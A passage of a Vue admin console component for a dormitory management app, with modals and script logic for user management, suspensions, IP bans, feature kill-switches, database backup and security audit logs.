                    <AppSelect v-model.number="clearLogsForm.older_than_days" class="input text-xs">
                        <option :value="0">លុបកំណត់ត្រាទាំងអស់ (All records except attacks)</option>
                        <option :value="7">ចាស់ជាង 7 ថ្ងៃ (Older than 7 days)</option>
                        <option :value="30">ចាស់ជាង 30 ថ្ងៃ (Older than 30 days)</option>
                        <option :value="90">ចាស់ជាង 90 ថ្ងៃ (Older than 90 days)</option>
                    </AppSelect>
                </div>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showClearLogsModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-danger"
                    :disabled="modalSaving"
                    @click="submitClearLogs"
                >
                    {{ modalSaving ? 'Clearing…' : 'Confirm Clear Logs' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: INSPECT AUDIT LOG DETAIL
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showLogDetailModal"
            title="Audit Event Details"
            subtitle="ព័ត៌មានលម្អិតនៃសកម្មភាពក្នុងប្រព័ន្ធ"
            size="md"
            @close="showLogDetailModal = false"
        >
            <div v-if="selectedAuditLog" class="space-y-3 text-xs">
                <div class="rounded-xl bg-slate-50 p-3.5 dark:bg-white/5 space-y-1.5">
                    <div class="flex items-center justify-between">
                        <span class="font-bold text-slate-900 dark:text-white text-sm">{{ selectedAuditLog.action }}</span>
                        <span class="badge text-[10px] font-bold uppercase" :class="getRoleBadgeClass(selectedAuditLog.role)">{{ selectedAuditLog.role }}</span>
                    </div>
                    <p class="text-slate-600 dark:text-slate-300 leading-relaxed">{{ selectedAuditLog.description }}</p>
                </div>

                <div class="grid grid-cols-2 gap-2.5 font-mono text-xs">
                    <div class="p-2.5 rounded-lg border border-slate-100 dark:border-white/5">
                        <span class="text-slate-400 text-[10px] block font-sans">User:</span>
                        <strong class="text-slate-800 dark:text-slate-200">{{ selectedAuditLog.user_name || 'System' }}</strong>
                        <p class="text-[10px] text-slate-400 truncate">{{ selectedAuditLog.user_email || '—' }}</p>
                    </div>
                    <div class="p-2.5 rounded-lg border border-slate-100 dark:border-white/5">
                        <span class="text-slate-400 text-[10px] block font-sans">IP Address:</span>
                        <strong class="text-slate-800 dark:text-slate-200">{{ selectedAuditLog.ip_address || '—' }}</strong>
                    </div>
                    <div class="p-2.5 rounded-lg border border-slate-100 dark:border-white/5">
                        <span class="text-slate-400 text-[10px] block font-sans">Method & URL:</span>
                        <span class="text-brand-600 font-bold">{{ selectedAuditLog.method }}</span>
                        <p class="text-[10px] truncate text-slate-600 dark:text-slate-400">{{ selectedAuditLog.url ? selectedAuditLog.url.replace(/^https?:\/\/[^\/]+/, '') : '—' }}</p>
                    </div>
                    <div class="p-2.5 rounded-lg border border-slate-100 dark:border-white/5">
                        <span class="text-slate-400 text-[10px] block font-sans">Timestamp:</span>
                        <span class="text-slate-700 dark:text-slate-300">{{ formatDateTime(selectedAuditLog.created_at) }}</span>
                    </div>
                </div>

                <div v-if="selectedAuditLog.metadata" class="space-y-1">
                    <span class="font-bold text-slate-700 dark:text-slate-300">Metadata:</span>
                    <pre class="rounded-xl bg-slate-900 p-3 font-mono text-[11px] text-slate-300 overflow-x-auto">{{ JSON.stringify(selectedAuditLog.metadata, null, 2) }}</pre>
                </div>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showLogDetailModal = false">Close</button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: MANUAL BAN IP (JAIL)
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showBanIpModal"
            title="ឃាត់/ចាប់ចង IP ដោយផ្ទាល់ (Manual IP Jail)"
            subtitle="Developer tool to instantly ban/jail any attacker IP address at Gate 2"
            size="md"
            @close="showBanIpModal = false"
        >
            <form id="ban-ip-form" class="space-y-4 text-xs" @submit.prevent="submitBanIp">
                <div class="rounded-xl border border-rose-500/30 bg-rose-500/10 p-3 text-rose-800 dark:text-rose-200 flex items-start gap-2">
                    <Ban class="h-4 w-4 shrink-0 mt-0.5 text-rose-600" />
                    <p>
                        IP ដែលត្រូវ Ban នឹងត្រូវបានទម្លាក់ចោលភ្លាមៗត្រឹម Gate 2 នៃ Security Shield (HTTP 403 Forbidden Drop) ដោយមិនអនុញ្ញាតឱ្យហោះចូល Controller ឬ Database ឡើយ។
                    </p>
                </div>

                <div>
                    <label class="label font-bold">អាសយដ្ឋាន IP (Attacker IP Address):</label>
                    <input
                        v-model="banIpForm.ip_address"
                        type="text"
                        required
                        class="input font-mono font-bold"
                        placeholder="e.g. 185.220.101.44 ឬ 192.168.1.50"
                    />
                </div>

                <div>
                    <label class="label font-bold">មូលហេតុនៃការ Ban (Reason & Context):</label>
                    <input
                        v-model="banIpForm.reason"
                        type="text"
                        required
                        class="input"
                        placeholder="e.g. Repeated malicious scanning / Exploit attempt detected"
                    />
                </div>

                <div>
                    <label class="label font-bold">ថិរវេលាឃាត់ទុក (Jail Term / Duration):</label>
                    <AppSelect v-model.number="banIpForm.hours" class="input text-xs font-semibold">
                        <option :value="1">1 ម៉ោង (1 Hour temporary cooldown)</option>
                        <option :value="6">6 ម៉ោង (6 Hours cooldown)</option>
                        <option :value="24">24 ម៉ោង (24 Hours / 1 Day ban)</option>
                        <option :value="168">7 ថ្ងៃ (7 Days / 1 Week ban)</option>
                        <option :value="720">30 ថ្ងៃ (30 Days / 1 Month ban)</option>
                        <option :value="0">អចិន្ត្រៃយ៍ (Permanent Ban / Lifetime Jail)</option>
                    </AppSelect>
                </div>

                <p v-if="banIpError" class="text-xs font-semibold text-rose-600">{{ banIpError }}</p>
            </form>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showBanIpModal = false">Cancel</button>
                <button
                    type="submit"
                    form="ban-ip-form"
                    class="btn btn-danger font-bold"
                    :disabled="banIpSaving"
                >
                    <Ban class="h-3.5 w-3.5" />
                    {{ banIpSaving ? 'Jailing…' : 'ឃាត់ IP ចូលគុកភ្លាមៗ (Jail IP Now)' }}
                </button>
            </template>
        </AppModal>

        <QuickRoleBillingModal
            :open="showQuickRoleModal"
            @close="showQuickRoleModal = false"
            @created="loadAll"
        />
    </div>
</template>

<script setup>
import QuickRoleBillingModal from '~/components/QuickRoleBillingModal.vue';
import {
    Activity,
    AlertTriangle,
    Ban,
    Building2,
    Calendar,
    CheckCircle2,
    Clock,
    Code2,
    Compass,
    Copy,
    Cpu,
    Database,
    Download,
    ExternalLink,
    Eye,
    FileText,
    Filter,
    Flame,
    Globe,
    GraduationCap,
    Info,
    KeyRound,
    Layers,
    Megaphone,
    MessageSquare,
    Pencil,
    Play,
    PlusCircle,
    QrCode,
    Receipt,
    RefreshCw,
    Search,
    Shield,
    ShieldAlert,
    ShieldCheck,
    Sliders,
    Tag,
    Terminal,
    ToggleRight,
    Trash2,
    UserPlus,
    Users,
    Wrench,
    Zap,
} from '@lucide/vue';
import { useAuthStore } from '~/stores/auth';
import { useApi } from '~/composables/useApi';
import { useToast } from '~/composables/useToast';
import { useConfirm } from '~/composables/useConfirm';
import { usePageTitle } from '~/composables/usePageTitle';
import { useFormat } from '~/composables/useFormat';

usePageTitle('System & Roles Console');

const auth = useAuthStore();
const api = useApi();
const toast = useToast();
const confirm = useConfirm();
const { formatDate } = useFormat();
const { t } = useLocale();

// ── Tabs & Loading ────────────────────────────────────────────────────────
const activeTab = ref('users');
/** The row of tab pills: it scrolls sideways on a phone. */
const tabStrip = ref(null);
const showQuickRoleModal = ref(false);
const loading = ref(false);
const loadingUsers = ref(false);
const loadingSystem = ref(false);
const cacheBusy = ref(false);
const backupBusy = ref(false);

// ── Users State ───────────────────────────────────────────────────────────
const users = ref([]);
const counts = ref({ total: 0, super_admin: 0, admin: 0, leader: 0, student: 0, suspended: 0 });
const search = ref('');
const roleFilter = ref('');
const suspendedFilter = ref('');
const pagination = reactive({
    current_page: 1,
    last_page: 1,
    per_page: 25,
    total: 0,
});

const roleOptions = [
    { value: '', label: 'All Roles', description: 'Show everyone in the system' },
    { value: 'super_admin', label: 'Super Admin', description: 'Root developer privileges' },
    { value: 'admin', label: 'Admin', description: 'Dormitory management' },
    { value: 'leader', label: 'Floor Leader', description: 'Floor and student oversight' },
    { value: 'student', label: 'Student', description: 'Resident user access' },
];

// ── System Diagnostics State ──────────────────────────────────────────────
const systemInfo = ref({
    php_version: '...',
    laravel_version: '...',
    environment: '...',
    debug_mode: false,
    database_driver: '...',
    database_name: '...',
    database_host: '...',
    server_time: new Date().toISOString(),
    timezone: 'Asia/Phnom_Penh',
});
const entityStats = ref({});

// ── Cache Terminal State ──────────────────────────────────────────────────
const terminalLogs = ref([
    {
        command: 'system:ready',
        output: 'GSCDorm Developer Super Admin CLI initialized.\nReady to dispatch commands directly to the backend kernel.',
    },
]);

// ── Modal State ───────────────────────────────────────────────────────────
const showCreateModal = ref(false);
const showRoleModal = ref(false);
const showPasswordModal = ref(false);
const showEditModal = ref(false);
const showSuspendModal = ref(false);
const selectedUser = ref(null);
const targetRole = ref('admin');
const newPassword = ref('');
const modalSaving = ref(false);
const modalError = ref('');

const suspendForm = reactive({
    reason: '',
    until: '',
    presetKey: '1_day',
});

const durationPresets = [
    { key: '1_hour', label: '1 Hour', hours: 1 },
    { key: '1_day', label: '1 Day', hours: 24 },
    { key: '3_days', label: '3 Days', hours: 72 },
    { key: '7_days', label: '7 Days', hours: 168 },
    { key: '30_days', label: '30 Days', hours: 720 },
];

const reasonPresets = [
    'បំពានបទបញ្ជាផ្ទៃក្នុងអន្តេវាសិកដ្ឋាន (Violation of Dormitory Rules)',
    'យឺតយ៉ាវក្នុងការទូទាត់ប្រាក់ថ្លៃស្នាក់នៅ (Overdue Dorm Fees)',
    'កំពុងស្ថិតក្រោមការត្រួតពិនិត្យ និងស៊ើបអង្កេត (Under Review / Investigation)',
    'វិធានការសន្តិសុខជាបណ្ដោះអាសន្ន (Temporary Security Precaution)',
];

const createForm = reactive({
    name: '',
    email: '',
    password: '',
    role: 'super_admin',
    phone: '',
});

const editForm = reactive({
    name: '',
    email: '',
    phone: '',
    role: 'admin',
});

// ── Feature & Route Kill-Switch State ─────────────────────────────────────
const featuresList = ref([]);
const customRulesList = ref([]);
const featureCounts = ref({ total: 10, enabled: 10, disabled: 0, custom_rules: 0 });
const featuresLoading = ref(false);

const showEditFeatureModal = ref(false);
const editingFeature = ref(null);
const editFeatureForm = reactive({
    name: '',
    disabled_message: '',
});

const showAddRuleModal = ref(false);
const newRuleForm = reactive({
    name: '',
    pattern: '',
    method: 'ALL',
    disabled_message: '',
});

// ── Audit Logs & Cyber Attack Intelligence State ─────────────────────────────
const auditLogsList = ref([]);
const auditStats = ref({
    total_events: 0,
    total_attacks: 0,
    blocked_attacks: 0,
    defense_rate: 100,
    roles: {},
    attack_types: {},
    severities: {},
    recent_threats: [],
});
const auditLoading = ref(false);
const auditStream = ref('threats');
const auditRoleFilter = ref('all');
const auditCategoryFilter = ref('all');
const auditSeverityFilter = ref('all');
const auditAttackTypeFilter = ref('all');
const auditSearch = ref('');
const auditPagination = reactive({
    current_page: 1,
    last_page: 1,
    total: 0,
    per_page: 20,
});

const selectedThreat = ref(null);
const showThreatModal = ref(false);
const showSimulateModal = ref(false);
const simulateType = ref('SQL_INJECTION');
const simulateRunning = ref(false);
const showClearLogsModal = ref(false);
const clearLogsForm = reactive({
    keep_attacks: true,
    older_than_days: 0,
});
const selectedAuditLog = ref(null);
const showLogDetailModal = ref(false);

// ── Active Defense & Firewall State ─────────────────────────────────────────
const defenseLoading = ref(false);
const defenseSaving = ref(false);
const defenseConfig = ref({
    shield_enabled: true,
    auto_ban_enabled: true,
    auto_ban_threshold: 2,
    auto_ban_hours: 24,
    rate_limit_enabled: true,
    rate_limit_rpm: 120,
    security_headers_enabled: true,
    input_sanitization_enabled: true,
    emergency_lockdown: false,
});
const bannedIps = ref([]);
const defenseStats = ref({
    total_active_bans: 0,
    total_attacks_detected: 0,
    attacks_24h: 0,
    emergency_lockdown: false,
});
const bannedIpSearch = ref('');
const bannedIpFilter = ref('all');

const showBanIpModal = ref(false);
const banIpSaving = ref(false);
const banIpError = ref('');
const banIpForm = reactive({
    ip_address: '',
    reason: '',
    hours: 24,
});

const filteredBannedIps = computed(() => {
    let list = bannedIps.value || [];
    if (bannedIpFilter.value === 'active') {
        list = list.filter(b => b.is_active);
    } else if (bannedIpFilter.value === 'inactive') {
        list = list.filter(b => !b.is_active);
    }
    if (bannedIpSearch.value) {
        const q = bannedIpSearch.value.toLowerCase().trim();
        list = list.filter(b =>
            (b.ip_address && b.ip_address.toLowerCase().includes(q)) ||
            (b.reason && b.reason.toLowerCase().includes(q)) ||
            (b.attack_type && b.attack_type.toLowerCase().includes(q))
        );
    }
    return list;
});

// ── Lifecycle ─────────────────────────────────────────────────────────────
/**
 * Tabs whose data has already been asked for.
 *
 * 'users' is the panel on screen when the page opens, and the threat counters
 * next to 'audit' are read on mount too (see `loadAll`), so neither has to ask
 * again when it is opened.
 */
const askedTabs = new Set(['users']);

/**
 * Open a tab, and ask for its data the first time it is shown.
 *
 * The page used to fill all five tabs in before it was even on screen - five
 * requests, four of them for panels nobody had clicked - and the panel that
 * was finally clicked then asked for its own data a second time. A tab now
 * costs one request, the first time it is opened; each panel's own refresh
 * button asks again when it is wanted.
 */
function openTab(tab) {
    activeTab.value = tab;

    // Six pills in a 320px strip: bring the one that was tapped into view, and
    // only the strip - not the page behind it - has to move.
    const strip = tabStrip.value;
    const pill = strip?.querySelector(`[data-tab="${tab}"]`);

    if (strip && pill) {
        const target = pill.offsetLeft - (strip.clientWidth - pill.offsetWidth) / 2;
        strip.scrollTo({ left: Math.max(0, target), behavior: 'smooth' });
    }

    if (askedTabs.has(tab)) return;
    askedTabs.add(tab);

    if (tab === 'system') fetchSystemInfo();
    else if (tab === 'features') fetchFeatures();
    else if (tab === 'audit') fetchAuditData();
    else if (tab === 'defense') fetchDefenseData();
}

onMounted(() => {
    loadAll();
});

/**
 * What the page shows before anything is clicked: the users table, and the
 * threat count on the audit tab (a security number the super admin should see
 * without hunting for it). Everything else waits to be opened.
 */
async function loadAll() {
    loading.value = true;
    await Promise.all([fetchUsers(), fetchAuditStats()]);
    loading.value = false;
}

// ── Fetch Users ───────────────────────────────────────────────────────────
let debounceTimer = null;
function debouncedFetchUsers() {
    clearTimeout(debounceTimer);
    debounceTimer = setTimeout(() => {
        pagination.current_page = 1;
        fetchUsers();
    }, 300);
}

function setRoleFilter(role) {
    roleFilter.value = role;
    pagination.current_page = 1;
    fetchUsers();
}

function changePage(page) {
    pagination.current_page = page;
    fetchUsers();
}

async function fetchUsers() {
    loadingUsers.value = true;
    try {
        const params = new URLSearchParams();
        if (search.value.trim()) params.append('search', search.value.trim());
        if (roleFilter.value) params.append('role', roleFilter.value);
        if (suspendedFilter.value === 'true') params.append('suspended', 'true');
        params.append('page', pagination.current_page);
        params.append('per_page', pagination.per_page);

        const res = await api.get(`/super-admin/users?${params.toString()}`);
        users.value = res.users?.data || [];
        counts.value = res.counts || counts.value;
        pagination.current_page = res.users?.current_page || 1;
        pagination.last_page = res.users?.last_page || 1;
        pagination.total = res.users?.total || 0;
    } catch (err) {
        toast.error(err.data?.message || 'Failed to load users');
    } finally {
        loadingUsers.value = false;
    }
}

// ── Fetch System Info ─────────────────────────────────────────────────────
async function fetchSystemInfo() {
    loadingSystem.value = true;
    try {
        const res = await api.get('/super-admin/system-info');
        systemInfo.value = res.system || systemInfo.value;
        entityStats.value = res.stats || {};
    } catch (err) {
        // silent or toast
    } finally {
        loadingSystem.value = false;
    }
}

// ── Database Backup ───────────────────────────────────────────────────────
/**
 * The name the file is saved under.
 *
 * Deliberately the same pattern the API puts in `Content-Disposition`
 * (`dormpay-backup-2026-10-27-021044.sql`); the download helper saves under the
 * name it is handed, so it is built here too.
 */
function backupFilename() {
    const now = new Date();
    const pad = (value) => String(value).padStart(2, '0');

    return `dormpay-backup-${now.getFullYear()}-${pad(now.getMonth() + 1)}-${pad(now.getDate())}`
        + `-${pad(now.getHours())}${pad(now.getMinutes())}${pad(now.getSeconds())}.sql`;
}

/**
 * One click, one file: every table and every row of the database as SQL.
 */
async function downloadDatabaseBackup() {
    if (backupBusy.value) return;
    backupBusy.value = true;
    try {
        await api.download('/super-admin/database/backup', backupFilename());
        toast.success('Backup downloaded', 'Every table and every row is in the file.');
    } catch (err) {
        toast.fromError(err, 'The backup could not be downloaded');
    } finally {
        backupBusy.value = false;
    }
}

// ── Cache Operations ──────────────────────────────────────────────────────
async function runClearCache(type) {
    cacheBusy.value = true;
    try {
        const res = await api.post('/super-admin/clear-cache', { type });
        const outputs = res.outputs || {};
        let outputStr = '';
        for (const [k, v] of Object.entries(outputs)) {
            outputStr += `[${k.toUpperCase()}] ${v || 'Cleared successfully'}\n`;
        }

        terminalLogs.value.unshift({
            command: `artisan ${type === 'all' ? 'optimize:clear' : `${type}:clear`}`,
            output: outputStr || res.message || 'Cache cleared.',
        });

        toast.success(res.message || 'Cache cleared successfully');
    } catch (err) {
        terminalLogs.value.unshift({
            command: `artisan ${type}:clear`,
            output: `ERROR: ${err.data?.message || err.message}`,
        });
        toast.error(err.data?.message || 'Failed to clear cache');
    } finally {
        cacheBusy.value = false;
    }
}

// ── Modals & Actions ──────────────────────────────────────────────────────
function openCreateModal() {
    modalError.value = '';
    createForm.name = '';
    createForm.email = '';
    createForm.password = generateRandomPassword();
    createForm.role = 'super_admin';
    createForm.phone = '';
    showCreateModal.value = true;
}

async function submitCreateUser() {
    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.post('/super-admin/users', createForm);
        toast.success(res.message || 'User created');
        showCreateModal.value = false;
        fetchUsers();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to create user';
    } finally {
        modalSaving.value = false;
    }
}

function openRoleModal(user) {
    selectedUser.value = user;
    targetRole.value = user.role;
    modalError.value = '';
    showRoleModal.value = true;
}

async function submitUpdateRole() {
    if (!selectedUser.value) return;
    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.put(`/super-admin/users/${selectedUser.value.id}/role`, {
            role: targetRole.value,
        });
        toast.success(res.message || 'Role updated');
        showRoleModal.value = false;
        fetchUsers();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to update role';
    } finally {
        modalSaving.value = false;
    }
}

function openPasswordModal(user) {
    selectedUser.value = user;
    newPassword.value = generateRandomPassword();
    modalError.value = '';
    showPasswordModal.value = true;
}

async function submitResetPassword() {
    if (!selectedUser.value || !newPassword.value) return;
    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.put(`/super-admin/users/${selectedUser.value.id}/password`, {
            password: newPassword.value,
        });
        toast.success(res.message || 'Password reset successfully');
        showPasswordModal.value = false;
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to reset password';
    } finally {
        modalSaving.value = false;
    }
}

function openEditModal(user) {
    selectedUser.value = user;
    editForm.name = user.name;
    editForm.email = user.email;
    editForm.phone = user.phone || '';
    editForm.role = user.role;
    modalError.value = '';
    showEditModal.value = true;
}

async function submitEditUser() {
    if (!selectedUser.value) return;
    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.put(`/super-admin/users/${selectedUser.value.id}`, editForm);
        toast.success(res.message || 'User details updated');
        showEditModal.value = false;
        fetchUsers();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to update user';
    } finally {
        modalSaving.value = false;
    }
}

async function deleteUser(user) {
    const ok = await confirm.ask({
        title: `Delete ${user.name}?`,
        message: `Are you sure you want to delete user account "${user.email}"? This action cannot be undone.`,
        confirmLabel: 'Delete Account',
        tone: 'danger',
    });

    if (!ok) return;

    try {
        const res = await api.delete(`/super-admin/users/${user.id}`);
        toast.success(res.message || 'User deleted');
        fetchUsers();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to delete user');
    }
}

// ── Suspension Operations ──────────────────────────────────────────────────
function toggleSuspendedFilter() {
    if (suspendedFilter.value === 'true') {
        suspendedFilter.value = '';
    } else {
        suspendedFilter.value = 'true';
        roleFilter.value = '';
    }
    pagination.current_page = 1;
    fetchUsers();
}

function formatToLocalDateTimeInput(date) {
    const pad = (n) => String(n).padStart(2, '0');
    const y = date.getFullYear();
    const m = pad(date.getMonth() + 1);
    const d = pad(date.getDate());
    const h = pad(date.getHours());
    const mi = pad(date.getMinutes());
    return `${y}-${m}-${d}T${h}:${mi}`;
}

function openSuspendModal(user) {
    selectedUser.value = user;
    suspendForm.reason = '';
    suspendForm.presetKey = '1_day';
    const target = new Date(Date.now() + 24 * 3600 * 1000);
    suspendForm.until = formatToLocalDateTimeInput(target);
    modalError.value = '';
    showSuspendModal.value = true;
}

function selectDurationPreset(preset) {
    suspendForm.presetKey = preset.key;
    const target = new Date(Date.now() + preset.hours * 3600 * 1000);
    suspendForm.until = formatToLocalDateTimeInput(target);
}

async function submitSuspendUser() {
    if (!selectedUser.value) return;
    if (!suspendForm.reason.trim()) {
        modalError.value = 'Please provide a reason for suspension.';
        return;
    }
    if (!suspendForm.until) {
        modalError.value = 'Please select a reopen date and time.';
        return;
    }
    if (new Date(suspendForm.until) <= new Date()) {
        modalError.value = 'Reopen time must be in the future.';
        return;
    }

    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.put(`/super-admin/users/${selectedUser.value.id}/suspend`, {
            reason: suspendForm.reason.trim(),
            until: suspendForm.until,
        });
        toast.success(res.message || 'User suspended successfully');
        showSuspendModal.value = false;
        fetchUsers();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to suspend user';
    } finally {
        modalSaving.value = false;
    }
}

async function handleUnsuspend(user) {
    const ok = await confirm.ask({
        title: `Open Account for ${user.name}?`,
        message: `Are you sure you want to lift the suspension for "${user.email}"? The user will be able to log in immediately.`,
        confirmLabel: 'Unsuspend Account',
        tone: 'primary',
    });
    if (!ok) return;

    try {
        const res = await api.put(`/super-admin/users/${user.id}/unsuspend`);
        toast.success(res.message || 'Suspension lifted successfully');
        fetchUsers();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to lift suspension');
    }
}

function formatDateTime(val) {
    if (!val) return '—';
    try {
        const d = new Date(val);
        return d.toLocaleDateString([], {
            year: 'numeric',
            month: 'short',
            day: 'numeric',
            hour: '2-digit',
            minute: '2-digit',
        });
    } catch {
        return val;
    }
}

// ── Helpers ───────────────────────────────────────────────────────────────
function roleBadgeClasses(role) {
    switch (role) {
        case 'super_admin':
            return 'bg-rose-50 text-rose-700 border border-rose-200 dark:bg-rose-950/40 dark:text-rose-300 dark:border-rose-800/40';
        case 'admin':
            return 'bg-violet-50 text-violet-700 border border-violet-200 dark:bg-violet-950/40 dark:text-violet-300 dark:border-violet-800/40';
        case 'leader':
            return 'bg-sky-50 text-sky-700 border border-sky-200 dark:bg-sky-950/40 dark:text-sky-300 dark:border-sky-800/40';
        case 'student':
        default:
            return 'bg-slate-100 text-slate-700 border border-slate-200 dark:bg-white/10 dark:text-slate-300 dark:border-white/10';
    }
}

function formatRole(role) {
    switch (role) {
        case 'super_admin': return 'Super Admin';
        case 'admin': return 'Admin';
        case 'leader': return 'Leader';
        case 'student': return 'Student';
        default: return role;
    }
}

function humaniseEntity(key) {
    return key.replace(/_/g, ' ');
}

function formatClock(isoString) {
    if (!isoString) return '...';
    try {
        const d = new Date(isoString);
        return d.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
    } catch {
        return isoString;
    }
}

// ── Feature & Route Kill-Switch Operations ────────────────────────────────
function getFeatureIcon(key) {
    switch (key) {
        case 'chat': return MessageSquare;
        case 'bakong_payment': return QrCode;
        case 'student_registration': return UserPlus;
        case 'google_auth': return Globe;
        case 'maintenance': return Wrench;
        case 'meetings': return Calendar;
        case 'documents': return FileText;
        case 'announcements': return Megaphone;
        case 'billing_generation': return Receipt;
        case 'room_discounts': return Tag;
        default: return Sliders;
    }
}

async function fetchFeatures() {
    featuresLoading.value = true;
    try {
        const res = await api.get('/super-admin/features');
        featuresList.value = res.features || [];
        customRulesList.value = res.custom_rules || [];
        if (res.counts) {
            featureCounts.value = res.counts;
        }
    } catch (err) {
        toast.error(err.data?.message || 'Failed to load system features');
    } finally {
        featuresLoading.value = false;
    }
}

async function toggleFeature(feat) {
    const nextState = !feat.enabled;
    const actionWord = nextState ? 'បើកដំណើរការឡើងវិញ (Enable)' : 'បិទដំណើរការភ្លាមៗ (Disable / Kill)';

    const ok = await confirm.ask({
        title: `${actionWord} ${feat.name}?`,
        message: nextState
            ? `មុខងារ "${feat.name}" នឹងត្រូវបានបើកដំណើរការឡើងវិញ សម្រាប់គ្រប់ User ទាំងអស់។`
            : `ការបិទមុខងារនេះ នឹងធ្វើឱ្យ Users ទាំងអស់ (សិស្ស, Leader, Admin) មិនអាចប្រើប្រាស់ route ទាំងនេះបានឡើយ (HTTP 503)។ មានតែ Developer Super Admin ប៉ុណ្ណោះដែលអាច bypass ដើម្បី test បាន។`,
        confirmLabel: nextState ? 'បើកដំណើរការ (Enable)' : 'បិទមុខងារ (Disable)',
        tone: nextState ? 'primary' : 'danger',
    });
    if (!ok) return;

    feat.saving = true;
    try {
        const res = await api.put(`/super-admin/features/${feat.key}/toggle`, {
            enabled: nextState,
        });
        toast.success(res.message || 'Feature status updated');
        await fetchFeatures();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to toggle feature');
    } finally {
        feat.saving = false;
    }
}

function openEditFeatureModal(feat) {
    editingFeature.value = feat;
    editFeatureForm.name = feat.name;
    editFeatureForm.disabled_message = feat.disabled_message;
    modalError.value = '';
    showEditFeatureModal.value = true;
}

async function submitUpdateFeature() {
    if (!editingFeature.value) return;
    modalError.value = '';
    modalSaving.value = true;
    try {
        const res = await api.put(`/super-admin/features/${editingFeature.value.key}`, {
            name: editFeatureForm.name,
            disabled_message: editFeatureForm.disabled_message,
        });
        toast.success(res.message || 'Feature details updated');
        showEditFeatureModal.value = false;
        await fetchFeatures();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to update feature';
    } finally {
        modalSaving.value = false;
    }
}

function openAddRuleModal() {
    newRuleForm.name = '';
    newRuleForm.pattern = '';
    newRuleForm.method = 'ALL';
    newRuleForm.disabled_message = 'មុខងារ ឬ Route នេះត្រូវបានបិទដំណើរការជាបណ្ដោះអាសន្នដោយ Super Admin។';
    modalError.value = '';
    showAddRuleModal.value = true;
}

async function submitAddCustomRule() {
    if (!newRuleForm.name || !newRuleForm.pattern) {
        modalError.value = 'សូមបញ្ចូលឈ្មោះ និង Route Pattern។';
        return;
    }
    modalError.value = '';
    modalSaving.value = true;
    try {
        const methods = newRuleForm.method === 'ALL' ? ['*'] : [newRuleForm.method];
        const res = await api.post('/super-admin/features/custom-rule', {
            name: newRuleForm.name,
            pattern: newRuleForm.pattern,
            methods: methods,
            disabled_message: newRuleForm.disabled_message,
        });
        toast.success(res.message || 'Custom route rule added');
        showAddRuleModal.value = false;
        await fetchFeatures();
    } catch (err) {
        modalError.value = err.data?.message || 'Failed to add rule';
    } finally {
        modalSaving.value = false;
    }
}

async function toggleCustomRule(rule) {
    const nextState = !(rule.enabled ?? true);
    try {
        const res = await api.put(`/super-admin/features/custom-rule/${rule.id}/toggle`, {
            enabled: nextState,
        });
        toast.success(res.message || 'Custom rule updated');
        await fetchFeatures();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to toggle rule');
    }
}

async function deleteCustomRule(rule) {
    const ok = await confirm.ask({
        title: `Delete Rule "${rule.name}"?`,
        message: `Are you sure you want to remove the kill-switch rule for pattern "${rule.pattern}"? Traffic will no longer be blocked.`,
        confirmLabel: 'Delete Rule',
        tone: 'danger',
    });
    if (!ok) return;

    try {
        const res = await api.delete(`/super-admin/features/custom-rule/${rule.id}`);
        toast.success(res.message || 'Rule deleted');
        await fetchFeatures();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to delete rule');
    }
}

function generateRandomPassword() {
    const chars = 'abcdefghjkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789!@#$';
    let pwd = '';
    for (let i = 0; i < 12; i++) {
        pwd += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return pwd;
}

// ── Audit Logs & Cyber Attack Intelligence Operations ────────────────────────
async function fetchAuditStats() {
    try {
        const res = await api.get('/super-admin/audit-logs/stats');
        if (res.stats) {
            auditStats.value = res.stats;
        }
    } catch (err) {
        // silent fallback
    }
}

let auditDebounceTimer = null;
function debouncedFetchAuditLogs() {
    clearTimeout(auditDebounceTimer);
    auditDebounceTimer = setTimeout(() => {
        auditPagination.current_page = 1;
        fetchAuditLogs();
    }, 300);
}

async function fetchAuditLogs() {
    auditLoading.value = true;
    try {
        const params = new URLSearchParams();
        params.append('page', auditPagination.current_page);
        params.append('per_page', auditPagination.per_page);
        if (auditSearch.value.trim()) params.append('search', auditSearch.value.trim());
        if (auditRoleFilter.value !== 'all') params.append('role', auditRoleFilter.value);
        if (auditCategoryFilter.value !== 'all') params.append('category', auditCategoryFilter.value);
        if (auditSeverityFilter.value !== 'all') params.append('severity', auditSeverityFilter.value);
        if (auditStream.value === 'threats') {
            params.append('type', 'attacks');
            if (auditAttackTypeFilter.value !== 'all') {
                params.append('attack_type', auditAttackTypeFilter.value);
            }
        } else {
            params.append('type', 'all');
        }

        const res = await api.get(`/super-admin/audit-logs?${params.toString()}`);
        auditLogsList.value = res.logs?.data || [];
        if (res.logs) {
            auditPagination.current_page = res.logs.current_page;
            auditPagination.last_page = res.logs.last_page;
            auditPagination.total = res.logs.total;
        }
    } catch (err) {
        toast.error(err.data?.message || 'Failed to load audit logs');
    } finally {
        auditLoading.value = false;
    }
}

async function fetchAuditData() {
    await Promise.all([fetchAuditStats(), fetchAuditLogs()]);
}

